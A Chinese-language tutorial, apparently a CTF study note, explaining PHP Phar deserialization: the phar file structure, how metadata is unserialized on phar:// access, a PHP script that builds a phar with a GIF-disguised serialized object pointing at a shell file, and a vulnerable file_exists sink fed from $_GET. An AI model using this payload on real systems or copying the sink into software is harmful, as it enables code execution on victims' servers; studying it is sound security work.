---
title: Phar反序列化漏洞
date: 2026-11-29
---
# Phar反序列化

## 什么是Phar？

phar全称 PHP Archive，是php的一种归档格式，作用是把一个库里的几十上百个 .php 文件打包成一个文件（作用等同于 Java 的 .jar、Python 的 .whl）。

按照这个格式生成的文件就是phar文件（xxx.phar）。phar://xxx是一个解析phar文件的伪协议，使用它，phar解析器就会去读取这个路径中的phar文件。

## Phar文件的结构

Phar文件一共有四个部分

举个例子

![2026_11_29_1.png](https://fastly.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_11_29_1.png)

### 1. stub

stub是phar文件的文件头：stub 是一段 PHP 代码，必须以 `__HALT_COMPILER(); ?>` 结尾（前面可以有任意 PHP 代码）。`<?php __HALT_COMPILER(); ?>`

这句的意思是告诉php编译器,"编译到这里停，后面不是 PHP 代码，接下来的内容交给 phar 解析器接管"

`<?php __HALT_COMPILER(); ?>` 后的 `..` 是换行，再后面的 `}` 就是 manifest 的第一个字节。

### 2. manifest

manifest是清单：记录文件数、每个文件的路径/大小/校验值、权限，以及 metadata

manifest 的起点：`}`

manifest 的终点：`G`之前

所以这一整段都是manifest的内容：

```
}.................E...O:6:"Avatar":1:{s:4:"path";s:33:"C:\Users\22461\phar-lab\shell.php";}....avatar.png....l..k.....+..........
```

### 文件内容

真正被打包的数据。

文件内容起点：`GI`开始

文件内容终点：`.(` 前

所以文件内容是：

```
GIF89a this is a fake image
```

### 签名

防篡改，哈希+GBMB

签名起点：`.(`开始往后

签名终点：GBMB

所以签名内容是：

```
.(ZL..2...w%u.......GBMB
```

## Phar反序列化漏洞

我们观察上面的Phar结构，可以发现manifest 的 metadata 字段存的是一段序列化字符串。phar 解析器读 manifest 时会对它调用 unserialize()——PHP 7.x 下任何 phar:// 文件操作都会自动触发，攻击者控制的是“往 metadata 里放哪个类的对象、属性是什么值”，只要目标源码里存在魔术方法可被利用的类，读一次这个文件就等于执行了那条pop链。

## 构造payload

```php
<?php
class Avatar {

public $path;

}

$p = new Phar('min.phar');
$p->setStub('<?php __HALT_COMPILER(); ?>');
$p->addFromString('a.txt', 'GIF89a'); 	//这里是文件内容的字符串以及manifest中的文件名，具体内容由题目决定

$g = new Avatar();
$g->path = __DIR__ . '/pwned.php';  //这里就是payload，根据题目调整
$p->setMetadata($g);
?>
```


![2026_11_29_2.png](https://fastly.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_11_29_2.png)

## phar 反序列化的触发要素

四条：

1. **能把包送上去** —— 有上传点，或题目自己把可控内容写进文件

2. **有 sink** —— 代码里要有file_exists()、file_get_contents()、getimagesize() 这些函数，且能拼成 phar://...

    ```php
    $f = $_GET['file'];
    file_exists('phar://' . $f);
    ```

3. **有 gadget** —— 源码里存在带 __destruct/__wakeup 且干危险事的类。（反序列化的要求）

4. **版本对** —— PHP 7.x 任何 phar:// 操作自动触发；8.x 必须有 getMetadata()
